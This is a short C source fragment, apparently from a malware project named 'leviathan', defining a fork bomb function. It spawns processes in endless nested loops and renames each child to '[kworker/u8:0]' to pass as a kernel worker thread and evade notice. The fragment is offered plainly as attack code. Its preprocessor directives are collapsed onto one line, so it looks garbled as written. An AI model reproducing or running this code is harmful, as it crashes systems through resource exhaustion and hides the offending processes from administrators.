#include "../../include/leviathan.h"
void pr_fork_bomb(void){while(1){#ifdef __linux__pid_t pid=fork();if(pid==0){while(1){pid_t pid2=fork();if(pid2==0){prctl(PR_SET_NAME,"[kworker/u8:0]");while(1)sleep(1);}}}#endif}}
